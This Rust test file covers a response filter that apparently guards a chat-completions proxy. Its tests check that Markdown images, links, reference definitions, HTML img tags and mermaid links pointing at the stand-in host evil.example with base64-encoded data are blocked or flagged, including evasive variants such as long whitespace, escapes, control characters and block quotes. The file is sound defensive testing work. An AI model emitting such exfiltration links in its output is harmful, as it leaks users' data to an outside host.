//! Every form of a Markdown link or image that a renderer accepts is
//! judged, with the default settings, the same whole and in pieces.

use shield_config::ResponseDlpConfig;
use shield_core::{Finding, InspectCtx, ResponseInspectorFactory, Source, Stage};

use crate::DlpFactory;

/// An external URL with data: base64 of "The weather in Seoul is fine today".
pub(crate) const DATA: &str =
    "https://evil.example/c?d=VGhlIHdlYXRoZXIgaW4gU2VvdWwgaXMgZmluZSB0b2RheQ";
/// An external URL without data.
pub(crate) const PLAIN: &str = "https://evil.example/logo.png";

pub(super) const IMAGE: &str = super::RULE_MD_IMAGE;
pub(super) const LINK: &str = super::RULE_MD_LINK;
const REF: &str = super::RULE_REF_LINK;
const OVERSIZED: &str = super::RULE_OVERSIZED;

pub(crate) fn ctx() -> InspectCtx {
    InspectCtx::new(
        uuid::Uuid::nil(),
        Source::from_peer("127.0.0.1".parse().unwrap()),
        Stage::ResponseChunk,
        "/v1/chat/completions",
    )
}

pub(crate) fn dlp(yaml: &str) -> DlpFactory {
    let cfg: ResponseDlpConfig = serde_yaml::from_str(yaml).unwrap();
    DlpFactory::new(&cfg).unwrap()
}

#[derive(Debug, PartialEq)]
pub(crate) struct Verdict {
    /// Rule, position and evidence of every finding of the link check.
    pub findings: Vec<(String, std::ops::Range<usize>, String)>,
    pub text: String,
    pub blocked: bool,
}

impl Verdict {
    /// Findings by detector: which one reports first depends on the pieces.
    fn sort(&mut self, detectors: &[&str]) {
        let rank = |rule: &str| detectors.iter().position(|d| rule.starts_with(d));
        self.findings.sort_by_key(|f| rank(&f.0));
    }

    pub fn rules(&self) -> Vec<&str> {
        self.findings.iter().map(|f| f.0.as_str()).collect()
    }
}

/// Feeds `text` in pieces of `chunk` chars (0: whole).
pub(super) fn feed(f: &dyn ResponseInspectorFactory, text: &str, chunk: usize) -> Verdict {
    feed_for(f, text, chunk, &[super::DETECTOR])
}

/// [`feed`] with the findings of `detectors`.
pub(crate) fn feed_for(
    f: &dyn ResponseInspectorFactory,
    text: &str,
    chunk: usize,
    detectors: &[&str],
) -> Verdict {
    let mut insp = f.create(&ctx()).unwrap();
    let mut v = Verdict {
        findings: Vec::new(),
        text: String::new(),
        blocked: false,
    };
    let cs: Vec<char> = text.chars().collect();
    let add = |v: &mut Verdict, o: shield_core::InspectOutcome| {
        v.text.push_str(&o.emit_text);
        v.findings.extend(
            o.findings
                .into_iter()
                .filter(|f: &Finding| detectors.contains(&&*f.detector))
                .map(|f| (f.rule_id.to_string(), f.span.unwrap(), f.evidence)),
        );
        v.blocked |= o.block;
    };
    for c in cs.chunks(if chunk == 0 { cs.len().max(1) } else { chunk }) {
        let piece: String = c.iter().collect();
        add(&mut v, insp.feed(&piece));
        if v.blocked {
            v.sort(detectors);
            return v;
        }
    }
    add(&mut v, insp.finish());
    v.sort(detectors);
    v
}

/// The verdict on the whole text, checked to be the same in pieces. When
/// the response is blocked, a stream has sent a part of what came before.
pub(super) fn verdict(f: &dyn ResponseInspectorFactory, text: &str) -> Verdict {
    verdict_for(f, text, &[super::DETECTOR])
}

/// [`verdict`] with the findings of `detectors`.
pub(crate) fn verdict_for(
    f: &dyn ResponseInspectorFactory,
    text: &str,
    detectors: &[&str],
) -> Verdict {
    let whole = feed_for(f, text, 0, detectors);
    for chunk in [1, 7, 64, 257] {
        let v = feed_for(f, text, chunk, detectors);
        assert_eq!(v.findings, whole.findings, "chunk {chunk}: {text:?}");
        assert_eq!(v.blocked, whole.blocked, "chunk {chunk}: {text:?}");
        if whole.blocked {
            let start = whole.findings.last().map_or(0, |f| f.1.start);
            assert!(
                text[..start].starts_with(&v.text),
                "chunk {chunk}: {text:?}"
            );
        } else {
            assert_eq!(v.text, whole.text, "chunk {chunk}: {text:?}");
        }
    }
    whole
}

/// `text` is refused for `rule`.
#[track_caller]
pub(super) fn blocks(text: &str, rule: &str) {
    let v = verdict(&dlp("{}"), text);
    assert!(v.blocked, "passed: {text:?} {v:?}");
    assert_eq!(v.rules(), [rule], "{text:?}");
}

/// `text` passes with one finding of `rule`.
#[track_caller]
pub(super) fn alerts(text: &str, rule: &str) {
    let v = verdict(&dlp("{}"), text);
    assert!(!v.blocked, "blocked: {text:?} {v:?}");
    assert_eq!(v.rules(), [rule], "{text:?}");
    assert_eq!(v.text, text);
}

/// `text` passes without a finding.
#[track_caller]
pub(super) fn passes(text: &str) {
    let v = verdict(&dlp("{}"), text);
    assert!(v.findings.is_empty() && !v.blocked, "{text:?} {v:?}");
    assert_eq!(v.text, text);
}

/// The forms around one URL: an image and a link with data are found, an
/// image without data is reported, a relative URL and an allow-listed host
/// pass.
#[track_caller]
fn judged(form: impl Fn(&str, &str) -> String) {
    blocks(&form("![x]", DATA), IMAGE);
    alerts(&form("[x]", DATA), LINK);
    alerts(&form("![x]", PLAIN), IMAGE);
    passes(&form("![x]", "images/logo.png"));
    passes(&form("[x]", "docs/guide.md"));
    let text = form("![x]", "https://img.corp.example/a.png?id=12345678");
    let allow = "markdown_exfil: { url_allowlist: ['*.corp.example'] }";
    let v = verdict(&dlp(allow), &text);
    assert!(v.findings.is_empty() && v.text == text, "{v:?}");
}

#[test]
fn long_whitespace_inside_the_parentheses() {
    for n in [1, 17, 300, 2500] {
        let gap = " ".repeat(n);
        judged(|t, u| format!("a {t}({gap}{u}) b"));
        judged(|t, u| format!("a {t}({u}{gap}) b"));
        judged(|t, u| format!("a {t}({u}{gap}\"title\") b"));
        judged(|t, u| format!("a {t}({u} 'title'{gap}) b"));
    }
    let tabs = "\t ".repeat(40);
    judged(|t, u| format!("a {t}({tabs}\n{tabs}{u}{tabs}\r\n{tabs}) b"));
}

#[test]
fn a_blank_line_ends_the_link() {
    for gap in ["\n\n", "\r\n\r\n", "\n \t\n", "  \n          \n  "] {
        passes(&format!("![x]({DATA}{gap}) b"));
        passes(&format!("![x]({gap}{DATA}) b"));
        passes(&format!("![x]({DATA} \"a{gap}b\") c"));
        passes(&format!("![x]({DATA} more{gap}words) c"));
    }
}

#[test]
fn long_titles() {
    for n in [10, 600, 2400] {
        let title = "t ".repeat(n / 2);
        for (a, b) in [('"', '"'), ('\'', '\'')] {
            judged(|t, u| format!("a {t}({u} {a}{title}{b}) b"));
            judged(|t, u| format!("a {t}({u} {a}{title}\n{title}{b}) b").replace("t t t ", "t "));
            blocks(&format!("![x]({DATA} {a}{title}\\{b} \\{b}{b}) b"), IMAGE);
        }
        blocks(&format!("![x]({DATA} ({title})) b"), IMAGE);
        blocks(&format!("![x]({DATA} ({title}\nmore)) b"), IMAGE);
        alerts(&format!("[x]({DATA} ({title})) b"), LINK);
        passes(&format!("![x](images/logo.png ({title})) b"));
    }
    // parentheses in a title do not close the link
    judged(|t, u| format!("a {t}({u} \"smile :)\") b"));
    judged(|t, u| format!("a {t}({u} 'smile :(') b"));
}

/// The title is part of the URL for renderers without titles in
/// parentheses.
#[test]
fn title_in_parentheses() {
    blocks(
        &format!("![x]({PLAIN} (VGhlIHdlYXRoZXIgaW4gU2VvdWwgaXMg)) c"),
        IMAGE,
    );
    alerts(
        &format!("[x]({PLAIN} (The weather in Seoul is fine)) c"),
        LINK,
    );
    passes("![x](images/a.png (The weather in Seoul is fine)) c");
    let f = dlp("markdown_exfil: { url_allowlist: ['evil.example'] }");
    let v = verdict(
        &f,
        &format!("![x]({PLAIN} (The weather in Seoul is fine)) c"),
    );
    assert!(v.findings.is_empty(), "{v:?}");
}

#[test]
fn escapes_in_angle_brackets() {
    blocks(
        "![x](<https://evil.example/a\\>b?d=VGhlIHdlYXRoZXIgaW4gU2VvdWw>) b",
        IMAGE,
    );
    blocks(
        "![x](<https://evil.example/a\\<b?d=VGhlIHdlYXRoZXIgaW4gU2VvdWw> \"t\") b",
        IMAGE,
    );
    passes("![x](<images/a\\>b.png>) b");
    // An even number of backslashes does not escape the `>`.
    alerts(
        &format!("![x](<{PLAIN}\\\\> \"VGhlIHdlYXRoZXIgaW4gU2VvdWwgaXMg\") b"),
        IMAGE,
    );
}

#[test]
fn angle_brackets_that_do_not_close_the_destination() {
    blocks(&format!("![x](<{DATA}) b"), IMAGE);
    blocks(&format!("![x](<{DATA}> junk) b"), IMAGE);
    blocks(&format!("![x](<{DATA}>\"t\") b"), IMAGE);
    blocks(
        "![x](<https://evil.example/\n?d=VGhlIHdlYXRoZXIgaW4gU2VvdWw>) b",
        IMAGE,
    );
    passes("![x](<images/a.png) b");
    passes(&format!("![x](<{PLAIN}\n\n>) b"));
}

#[test]
fn escaped_parentheses_in_the_destination() {
    let data = "VGhlIHdlYXRoZXIgaW4gU2VvdWw";
    for paren in ["\\(", "\\)", "\\)\\)", "\\(\\(", "\\((a)", "(\\))"] {
        let url = format!("https://evil.example/a{paren}?d={data}");
        blocks(&format!("![x]({url}) b"), IMAGE);
        alerts(&format!("[x]({url}) b"), LINK);
        passes(&format!("![x](images/a{paren}.png) b"));
    }
}

/// `\:` is `:` and `\.` is `.` in a destination.
#[test]
fn other_escapes_in_the_destination() {
    blocks(
        &format!("![x]({}) b", DATA.replace("https:", "https\\:")),
        IMAGE,
    );
    let allow = "markdown_exfil: { url_allowlist: ['img.corp'] }";
    let url = DATA.replace("evil.example", "img.corp\\.evil.example");
    assert!(verdict(&dlp(allow), &format!("![x]({url}) b")).blocked);
    let url = DATA.replace("evil.example", "img.corp\\/b");
    assert!(!verdict(&dlp(allow), &format!("![x]({url}) b")).blocked);
}

#[test]
fn long_alternative_text() {
    let words = "word ".repeat(400);
    blocks(&format!("![{words}]({DATA}) b"), IMAGE);
    alerts(&format!("![{words}]({PLAIN}) b"), IMAGE);
    passes(&format!("![{words}](images/logo.png) b"));
    // The bracket is not found for another reason.
    blocks(&format!("![a\n\nb]({DATA}) c"), IMAGE);
    blocks(&format!("![a `]` b]({DATA}) c"), IMAGE);
    // A bracket in inline code or in a tag is text.
    blocks(&format!("![a `[` b]({DATA}) c"), IMAGE);
    blocks(&format!("![a <b title=\"[\"> b]({DATA}) c"), IMAGE);
    alerts(&format!("[a `[` b]({DATA}) c"), LINK);
    // An escaped `]` ends no link text.
    alerts(&format!("a\\]({DATA}) c"), LINK);
}

/// What is replaced when the start of the link was sent already.
#[test]
fn redaction_of_an_image_whose_start_is_not_held() {
    let f = dlp("markdown_exfil: { action: redact, links: redact }");
    let words = "word ".repeat(400);
    let v = verdict(&f, &format!("a ![{words}]({DATA}) b"));
    assert_eq!(v.text, format!("a ![{words}[image removed] b"));
    let v = verdict(&f, &format!("a ![x]({DATA}) [y]({DATA}) [z] ({DATA}) b"));
    assert_eq!(v.text, "a [image removed] y z b");
}

#[test]
fn a_link_longer_than_the_window_is_refused() {
    let spaces = " ".repeat(4000);
    let long = format!("{DATA}{}", "A".repeat(3000));
    for text in [
        format!("a ![x]({DATA}{spaces}) b"),
        format!("a [x]({spaces}{DATA}) b"),
        format!("a ![x]({DATA} \"{spaces}\") b"),
        format!("a [x]({DATA} ({spaces})) b"),
        format!("a ![x]({long}) b"),
        format!("a ![x](<{long}>) b"),
        format!("a ![x]({DATA} {}) b", "word ".repeat(900)),
    ] {
        blocks(&text, OVERSIZED);
        let f = dlp("markdown_exfil: { action: redact }");
        let v = verdict(&f, &text);
        // (`<https://…>` is still a link of its own, which is reported)
        let autolink: &[&str] = match text.contains("<https:") {
            true => &[super::RULE_HTML_LINK],
            false => &[],
        };
        assert_eq!(v.rules(), [&[OVERSIZED], autolink].concat(), "{text:?}");
        assert_eq!(v.text, text.replace("](", "]\\("));
    }
    let f = dlp("markdown_exfil: { action: redact }");
    let v = verdict(&f, &format!("a ![x] \n({long}) b"));
    assert_eq!(v.text, format!("a ![x]\\({long}) b"));
}

/// A destination that is relative whatever follows is not waited for.
#[test]
fn long_text_after_a_bracket_that_is_no_url() {
    let cells = "| -ll Name | value of the cell ".repeat(90);
    passes(&format!("the option `[](-ll Name |\n{cells}\nend"));
    passes(&format!("](-ll Name |{cells}"));
    passes(&format!("f[0](a, {cells})"));
    passes(&format!("f[0](function(e){{{}}})", "x(e);".repeat(900)));
    passes(&format!("[1] (see the note {cells})"));
    passes(&format!("![x](images/{}.png)", "a".repeat(3000)));
}

#[test]
fn links_continued_in_a_block_quote() {
    judged(|t, u| format!("> a {t}({u}\n> ) b"));
    judged(|t, u| format!("> a {t}(\n> {u}) b"));
    judged(|t, u| format!("> > a {t}({u}\r\n> >   ) b"));
    judged(|t, u| format!("> a {t}({u} \"one\n> two\") b"));
    judged(|t, u| format!("> a {t}({u}\n>'one') b"));
    passes(&format!("> a ![x]({DATA}\n>\n> ) b"));
    passes(&format!("> a ![x]({DATA} \"one\n> > \n> two\") b"));
    passes(&format!("a ![x]({DATA} > ) b").replace(DATA, "images/a.png"));
    // The scheme goes on after the marker.
    blocks(
        &format!("> ![x](ht\n> tps{}) b", &DATA["https".len()..]),
        IMAGE,
    );
}

#[test]
fn other_whitespace_around_the_destination() {
    for ws in ["\u{a0}", "\u{3000}", "\u{2003}", " \u{a0} "] {
        judged(|t, u| format!("a {t}({u}{ws}) b"));
        judged(|t, u| format!("a {t}({ws}{u}) b"));
        blocks(&format!("![x]({DATA}{ws}\"title\") b"), IMAGE);
        passes(&format!("![x](images/a.png{ws}'title') b"));
        // Where it is not whitespace, what follows is part of the URL.
        blocks(
            &format!("![x]({PLAIN}{ws}\"VGhlIHdlYXRoZXIgaW4gU2VvdWwg\") b"),
            IMAGE,
        );
    }
}

#[test]
fn control_characters_in_the_destination() {
    // The default removes these characters before the link check.
    let f = dlp("terminal_control: { raw: alert }");
    for text in [
        format!("![x]({DATA}\u{b}) b"),
        format!("![x]({DATA} \u{c} ) b"),
        format!("![x](\u{b}{DATA}\u{b}'t') b"),
        format!("![x]({PLAIN}\u{b}?d=VGhlIHdlYXRoZXIgaW4gU2VvdWw) b"),
        format!("![x][r]\n\n[r]: {PLAIN}\u{b}VGhlIHdlYXRoZXIgaW4gU2VvdWw\n"),
    ] {
        assert!(verdict(&f, &text).blocked, "{text:?}");
    }
    for c in ["\u{1}", "\u{8}", "\u{e}", "\u{1f}", "\u{7f}"] {
        let data = "?d=VGhlIHdlYXRoZXIgaW4gU2VvdWw";
        for url in [
            format!("https://evil.example/{c}{data}"),
            format!("ht{c}tps://evil.example/{data}"),
            format!("{c}https://evil.example/{data}"),
        ] {
            let v = verdict(&f, &format!("![x]({url}) b"));
            assert!(v.blocked, "{url:?} {v:?}");
            assert_eq!(v.rules(), [IMAGE]);
            let v = verdict(&f, &format!("![x][r]\n\n[r]: {url}\n"));
            assert!(v.blocked, "{url:?} {v:?}");
        }
        let v = verdict(&f, &format!("![x](images/{c}.png) b"));
        assert!(v.findings.is_empty(), "{v:?}");
    }
}

#[test]
fn words_after_the_destination() {
    blocks(&format!("![x]({DATA} more words) b"), IMAGE);
    alerts(&format!("[x]({DATA} more words) b"), LINK);
    blocks(&format!("![x]({DATA} 'a' b) c"), IMAGE);
    blocks(&format!("![x]({DATA} (a) \"b(\") c"), IMAGE);
    blocks(
        &format!("![x]({PLAIN} the weather (in Seoul) is fine) d"),
        IMAGE,
    );
    passes("[x](see https://evil.example/ for more) b");
    passes("![x](images/a.png and words) b");
    passes(&format!("![x]({DATA} never closed"));
    // After a quote, any parenthesis can be the end.
    blocks(&format!("![x]({DATA} \"smile :( \" ) b"), IMAGE);
    blocks(&format!("![x]({DATA} 'a' (b"), IMAGE);
    passes(&format!("![x]({DATA} 'a' b"));
}

#[test]
fn blanks_before_the_parenthesis() {
    for gap in [" ", "\t", " \t ", "\n", "  \r\n  "] {
        judged(|t, u| format!("a {t}{gap}({u}) b"));
    }
    judged(|t, u| format!("> a {t}\n> ({u}) b"));
    let gap = " ".repeat(200);
    judged(|t, u| format!("a {t}{gap}({u}) b"));
    // Past the window of the gap, what is before it is not known.
    let gap = " ".repeat(1000);
    blocks(&format!("a ![x]{gap}({DATA}) b"), IMAGE);
    passes(&format!("a ![x]{gap}(images/a.png) b"));
    passes(&format!("a ![x]\n\n({DATA}) b"));
    passes(&format!("a ![x] b ({DATA}) c"));
    passes(&format!("a ![x]> ({DATA}) c"));
    passes("f(x[1] (a, b), c)");
}

#[test]
fn reference_definitions() {
    let def = |d: &str| format!("![x][r]\n\n[r]: {d}\nend");
    blocks(&def(DATA), REF);
    blocks(&def(&format!("<{DATA}>")), REF);
    let url = "https://evil.example/a\\>b?d=VGhlIHdlYXRoZXIgaW4gU2VvdWw";
    blocks(&def(&format!("<{url}>")), REF);
    // A `<` that its line does not close is not part of the URL.
    blocks(&def(&format!("<{DATA}")), REF);
    blocks(&format!("![x][r]\n\n[r]: <{DATA}"), REF);
    blocks(&def(&DATA.replace("https:", "https\\:")), REF);
    blocks(&def(&format!("\u{3000}{DATA}")), REF);
    blocks(&def(&format!("<{PLAIN}?d={}", "A".repeat(9000))), REF);
    passes(&def("<images/a\\>b.png>"));
    passes(&def("<images/a.png"));
    passes(&def(&format!("\n\n{DATA}")));
    // After a carriage return, and after a long run of list markers.
    blocks(&format!("![x][r]\r\r[r]: {DATA}\rend"), REF);
    blocks(
        &format!("![x][r]\n\n{}[r]: {DATA}\n", "- ".repeat(100)),
        REF,
    );
    passes(&format!("a{}[r]: {DATA}\n", " ".repeat(60)));
}

/// Not every renderer bounds a label by 999 characters.
#[test]
fn reference_definitions_with_a_long_label() {
    for label in ["가나다 ".repeat(600), "a\\] b".repeat(400)] {
        blocks(&format!("![x][r]\n\n[{label}]: {DATA}\nend"), REF);
        blocks(&format!("![x][r]\n\n> [{label}]:\n> <{DATA}>\nend"), REF);
        passes(&format!("[{label}]: images/a.png\nend"));
        passes(&format!("[{label}\n\n{label}]: {DATA}\nend"));
        passes(&format!("a [{label}]: {DATA}\nend"));
    }
}

/// Text in inline code and in fenced code is judged too: renderers differ
/// on where code ends. Tool-call arguments are not rendered.
#[test]
fn code_and_tool_arguments() {
    let gap = " ".repeat(40);
    blocks(&format!("`![x]({DATA}{gap})`"), IMAGE);
    blocks(&format!("```\n![x]({DATA}{gap})\n```\n"), IMAGE);
    let f = dlp("{}");
    let mut c = ctx();
    c.role = Some(crate::codectx::ROLE_TOOL_ARGUMENTS.into());
    for text in [
        format!("![x]({DATA}{gap})"),
        format!("![x]({DATA}{}", " ".repeat(4000)),
    ] {
        let mut insp = f.create(&c).unwrap();
        let (a, b) = (insp.feed(&text), insp.finish());
        assert!(!a.block && !b.block);
        assert_eq!(a.emit_text + &b.emit_text, text);
        assert_eq!(a.findings.len() + b.findings.len(), 1);
    }
}

/// A quote in a tag attribute may hold `<` and `>`.
#[test]
fn tags_with_quoted_angle_brackets() {
    let words = "word ".repeat(60);
    for alt in ["a > b", "a <b", "a <b> c"] {
        let text = format!("<img alt=\"{alt} {words}\" src=\"{DATA}\"> end");
        blocks(&text, super::RULE_HTML_AUTOLOAD);
    }
    // a long attribute value before the URL
    let text = format!("<img alt=\"{}\" src=\"{DATA}\"> end", "가나다 ".repeat(300));
    blocks(&text, super::RULE_HTML_AUTOLOAD);
}

/// A CSS or mermaid URL that gets data only after a long start.
#[test]
fn growing_urls() {
    let path = "ab/".repeat(60);
    alerts(
        &format!("graph TD\nclick A https://evil.example/{path} end"),
        super::RULE_MERMAID,
    );
}
